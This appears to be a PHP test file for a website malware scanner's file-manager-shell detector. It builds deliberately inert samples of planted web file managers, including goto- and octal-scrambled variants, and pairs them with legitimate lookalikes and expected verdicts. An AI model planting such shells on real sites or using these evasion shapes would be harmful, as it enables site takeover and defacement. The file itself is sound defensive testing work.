<?php
/**
 * A file manager in one file, hidden in a made-up folder (SERV-82).
 *
 * Named index.php or about.php, 11 to 60 KB, the longest 137 KB on one line,
 * plain or scrambled with goto. They list, upload, write, delete, rename and
 * chmod whatever the request names; one put a defaced home page back. Nothing
 * reported them: file_manager_shell wants command execution, open_upload_page
 * stands aside for a page with any check in it.
 *
 * The other half is every honest program that does the same: Tiny File
 * Manager, WP File Manager, an FTP class, an installer.
 *
 * INERT: the shapes below were written for this test from a description. Every
 * path they would touch starts with /nonexistent/. "~" splits the names so
 * that this file is not itself one of them. No real sample was available here.
 */

require_once __DIR__ . '/assert.php';
$ctx = require __DIR__ . '/bootstrap.php';
require_once __DIR__ . '/engines.php';

$R = '/home/a/public_html/';
$ACT = ['standalone_file_manager', 'critical']; $REP = ['standalone_file_manager_review', 'medium']; $NO = [null, null];
$C = [];
$add = function (string $what, string $path, string $php, array $want) use (&$C, $R) {
    $C[] = [$what, $R . $path, "<?php\n" . str_replace('~', '', $php), $want[0], $want[1]];
};
$body = '$d = "/nonexistent/" . (isset($_GET["d"]) ? $_GET["d"] : "");
if (isset($_FILES["u"])) { move_up~loaded_file($_FILES["u"]["tmp_name"], $d . "/" . $_FILES["u"]["name"]); }
if (isset($_GET["del"])) { $f = $d . "/" . $_GET["del"]; is_dir($f) ? rm~dir($f) : un~link($f); }
if (isset($_POST["to"])) { ren~ame($d . "/" . $_POST["from"], $d . "/" . $_POST["to"]); }
if (isset($_POST["mode"])) { ch~mod($d . "/" . $_POST["f"], octdec($_POST["mode"])); }
if (isset($_POST["text"])) { file_put~_contents($d . "/" . $_POST["f"], $_POST["text"]); }
foreach (scan~dir($d) as $f) { echo "<a href=\'?d=$d/$f\'>$f</a><br>"; }
echo \'<form method="post" enctype="multipart/form-data"><input type="file" name="u"><textarea name="text"></textarea></form>\';
';
$login = 'session_start(); if (isset($_POST["pass"]) && md5($_POST["pass"]) === "0123456789abcdef0123456789abcdef") { $_SESSION["logged"] = 1; }
if (empty($_SESSION["logged"])) { echo "<form method=post><input name=pass></form>"; exit; }' . "\n";

// ── Found ────────────────────────────────────────────────────────────────────
foreach (['a folder named with numbers' => '84213/index.php', 'a made-up folder' => 'qzkfwp/about.php', 'the site root' => 'about.php',
          'a plugin folder' => 'wp-content/plugins/zz/index.php', 'uploads' => 'wp-content/uploads/2026/index.php'] as $w => $p) {
    $add("a plain one in $w", $p, $body, $ACT);
}
$add('one with functions and their arguments', 'x1/index.php',
     'function z_rm($p) { if (is_dir($p)) { foreach (scan~dir($p) as $x) { z_rm($p . "/" . $x); } rm~dir($p); } else { un~link($p); } }
function z_list($q) { $h = open~dir($q); while (($e = read~dir($h)) !== false) { echo $e; } }
function z_put($a, $b) { $h = fopen($a, "w"); fwr~ite($h, $b); fclose($h); }
$cwd = "/nonexistent/" . $_REQUEST["p"]; $act = $_REQUEST["a"];
switch ($act) { case "rm": z_rm($cwd); break; case "put": z_put($cwd, $_POST["c"]); break; case "ls": z_list($cwd); break;
case "mv": ren~ame($cwd, "/nonexistent/" . $_POST["n"]); break; case "up": move_up~loaded_file($_FILES["f"]["tmp_name"], $cwd . $_FILES["f"]["name"]); }', $ACT);
$add('one that calls functions by name', 'x2/index.php',
     '$u = "un~link"; $l = "scan~dir"; $d = "/nonexistent/" . $_GET["d"]; $u($d . $_GET["x"]); print_r($l($d)); ch~mod($d, 0644); ren~ame($d, $_GET["n"]);
file_put~_contents($d, $_POST["t"]); copy($_FILES["f"]["tmp_name"], $d . "/a");', $ACT);
$add('its own login does not help in uploads', 'wp-content/uploads/83/index.php', $login . $body, $ACT);
$add('nor in wp-includes', 'wp-includes/qzkf/about.php', $login . $body, $ACT);
$add('nor a nonce named in a comment or a string', 'x3/index.php', "// wp_verify_nonce(\$x); defined('ABSPATH') || exit;\n\$s = 'current_user_can(1) defined(\"ABSPATH\") || exit;';\n" . $body, $ACT);

// The shape that was used: a file of small functions, fed by a helper, with cookies and curl.
$funcs = 'function rq($k, $d = "") { return isset($_REQUEST[$k]) ? $_REQUEST[$k] : $d; }
function here() { $p = rq("p", isset($_COOKIE["cwd"]) ? $_COOKIE["cwd"] : getcwd()); return "/nonexistent/" . base~64_decode($p); }
function kill($p, $opt = array("deep" => 1)) { if (is_dir($p)) { foreach (array_diff(scan~dir($p), array(".", "..")) as $f) { kill($p . "/" . $f); } return @rm~dir($p); } return @un~link($p); }
function save($p, $c) { $h = @fopen($p, "wb"); $r = fwr~ite($h, $c); fclose($h); return $r; }
function perms($p, $m) { return @ch~mod($p, octdec($m)); }
function fetch($u) { $c = curl~_init($u); curl_setopt($c, CURLOPT_RETURNTRANSFER, 1); return curl~_exec($c); }
function rows($d) { $o = ""; foreach (scan~dir($d) as $f) { $o .= "<tr><td>" . htmlspecialchars($f) . "</td></tr>"; } return $o; }
$dir = here(); setcookie("cwd", rq("p")); $file = $dir . "/" . rq("f");
switch (rq("a")) { case "del": kill($file); break; case "save": save($file, rq("c")); break; case "mv": @ren~ame($file, $dir . "/" . rq("n")); break;
case "mode": perms($file, rq("m")); break; case "get": save($file, fetch(rq("u"))); break;
case "up": foreach ($_FILES["f"]["tmp_name"] as $i => $t) { @move_up~loaded_file($t, $dir . "/" . $_FILES["f"]["name"][$i]); } break; }
echo rows($dir);';
$add('a file of functions in a folder of 8 hex characters', '3fa81c07/index.php', $funcs, $ACT);
$add('the same anywhere else', 'shop/about.php', $funcs, $ACT);
$add('the same with a login, in that folder', '3fa81c07/index.php', $login . $funcs, $ACT);
$add('the same with a login, in an ordinary folder', 'tools/index.php', $login . $funcs, $REP);
$add('Tiny File Manager, put in such a folder by its owner', '3fa81c07/index.php', "// Tiny File Manager\n" . $login . $funcs, $REP);
$add('one that changes folder first and lists "."', 'x9/index.php', '@chdir("/nonexistent/" . $_POST["d"]); print_r(scan~dir(".")); un~link($_POST["x"]); ren~ame($_POST["a"], $_POST["b"]);
file_put~_contents($_POST["f"], $_POST["t"]); $t = $_FILES["u"]["tmp_name"]; copy($t, $_POST["n"]);', $ACT);
$add('one that is told what to do in JSON', 'x8/index.php', '$q = json_decode(file_get_contents("php://input"), true); $p = "/nonexistent/" . $q["p"]; un~link($p); ren~ame($p, $q["n"]); ch~mod($p, 0644);
print_r(scan~dir($p)); file_put~_contents($p, $q["t"]); move_up~loaded_file($_FILES["f"]["tmp_name"], $p);', $ACT);

/** The statements of $body, jumped between in another order; with names as \octal when asked. */
$goto = function (string $php, bool $octal): string {
    $s = array_values(array_filter(explode("\n", $php)));
    while (count($s) < 14) { $s[] = '$z' . count($s) . ' = ' . count($s) . ';'; }
    $lab = function (int $i): string { return 'Kq' . substr(md5("l$i"), 0, 5); };
    $out = '$a0 = 1; goto ' . $lab(0) . '; '; $at = range(0, count($s) - 1);
    mt_srand(82); shuffle($at);
    foreach ($at as $i) { $out .= $lab($i) . ': ' . $s[$i] . ' goto ' . $lab($i + 1) . '; '; }
    $out .= $lab(count($s)) . ': ';
    if (!$octal) { return $out; }
    return (string) preg_replace_callback('/"([^"$\\\\\']+)"/', function (array $m): string {
        return '"' . implode('', array_map(function ($c) { return '\\' . decoct(ord($c)); }, str_split($m[1]))) . '"';
    }, $out);
};
$plain = str_replace('~', '', $body);
$add('one scrambled with goto', '4471/index.php', $goto($plain, false), $ACT);
$add('scrambled, and its words written as octal', '4471/about.php', $goto($plain, true), $ACT);
$add('scrambled, with a login', '4471/a.php', $goto(str_replace("\n", ' ', $login) . "\n" . $plain, false), $ACT);
$add('137 KB on one line', '4471/b.php', '$i = "' . str_repeat('iVBORw0K ', 15000) . '"; ' . str_replace("\n", ' ', $body), $ACT);

// ── Reported: it may be the owner's ──────────────────────────────────────────
$add('one with a login of its own', 'files/index.php', $login . $body, $REP);
$add('one that loads the program it belongs to', 'app/files.php', 'require __DIR__ . "/init.php";' . "\n" . $body, ['open_upload_page_review', 'medium']);      // the older of two reports speaks
$add('one behind a secret in the address', 'files/z.php', 'if ($_GET["k"] !== "zq-secret") { die; }' . "\n" . $body, $REP);

// One unused call must not hide a shell, so these are on the list as well.
$add('a plugin page with a nonce', 'wp-content/plugins/fm/admin.php', 'check_admin_referer("fm"); ' . $body, $REP);
$add('a plugin page only WordPress can load', 'wp-content/plugins/fm/page.php', 'defined("ABSPATH") || exit; ' . $body, $REP);
$add('a billing module', 'billing/modules/addons/fm.php', 'if (!defined("WHMCS")) { die("no"); } ' . $body, $REP);

// ── Left alone ───────────────────────────────────────────────────────────────
$add('a library that does all of it', 'wp-content/plugins/fm/lib.php', 'defined("ABSPATH") || exit; class Zz { } ' . $body, $NO);
$add('a file manager written as a class', 'zz/fm.php', 'class Fm { public $d; function go() { $this->d = "/nonexistent/" . $_GET["d"]; print_r(scan~dir($this->d)); un~link($this->d . $_GET["x"]);
ren~ame($this->d, $_GET["n"]); ch~mod($this->d, 0644); file_put~_contents($this->d, $_POST["t"]); move_up~loaded_file($_FILES["f"]["tmp_name"], $this->d); } } (new Fm())->go();', $REP);
$add('a file system class', 'wp-content/plugins/zz/class-ftp.php',
     'class Zz_Ftp { function rm($p) { return un~link($p); } function mv($a, $b) { return ren~ame($a, $b); } function mode($p, $m) { return ch~mod($p, $m); }
function ls($p) { return scan~dir($p); } function put($p, $c) { return file_put~_contents($p, $c); } function up($t, $p) { return move_up~loaded_file($t, $p); } }', $NO);
$add('a framework\'s front page', 'app/public/index.php', 'use Illuminate\Http\Request; define("LARAVEL_START", microtime(true)); require __DIR__ . "/../vendor/autoload.php";
$app = require_once __DIR__ . "/../bootstrap/app.php"; $app->handleRequest(Request::capture());', $NO);
$add('an installer that unpacks and cleans up', 'installer.php', '$dir = "/nonexistent/x"; $step = (int) $_POST["step"];
if ($step === 1) { move_up~loaded_file($_FILES["a"]["tmp_name"], "$dir/site.zip"); foreach (scan~dir($dir) as $f) { ch~mod("$dir/$f", 0644); } }
if ($step === 2) { ren~ame("$dir/a", "$dir/b"); file_put~_contents("$dir/log", "done"); un~link("$dir/site.zip"); }', $NO);
$add('a gallery that uploads, lists and deletes', 'gallery/index.php', 'require "auth.php"; $d = "/nonexistent/g/" . $_GET["album"];
move_up~loaded_file($_FILES["f"]["tmp_name"], $d . "/a.jpg"); un~link($d . "/" . $_GET["del"]); print_r(gl~ob($d . "/*.jpg"));', $NO);

t_engines($ctx, $C);

t_ok(in_array('standalone_file_manager', Heuristics::QUARANTINE_ONLY, true), 'what is moved keeps a copy: it might be the owner\'s own tool');
$seed = json_decode((string) file_get_contents($ctx['repo'] . '/backend/data/learned-seed.json'), true);
t_eq(29, count(array_filter($seed, function ($s) { return $s['from'] === 'incident-2026-12-13b'; })), 'the 29 files found after the last release are known by fingerprint');
$late = array_column(array_filter($seed, function ($s) { return $s['from'] === 'incident-2026-12-13c'; }), 'value');
t_eq([42, true], [count($late), in_array('incident-2026-12-13c', Prevent::KIT_FROM, true)], 'and the 42 found since, which both engines act on');
t_contains((string) file_get_contents($ctx['repo'] . '/backend/daemon/monitor.py'), "'incident-2026-12-13c'", 'the monitor too');
t_eq(count($seed), count(array_unique(array_map(function ($s) { return $s['kind'] . $s['value']; }, $seed))), 'no fingerprint is listed twice');
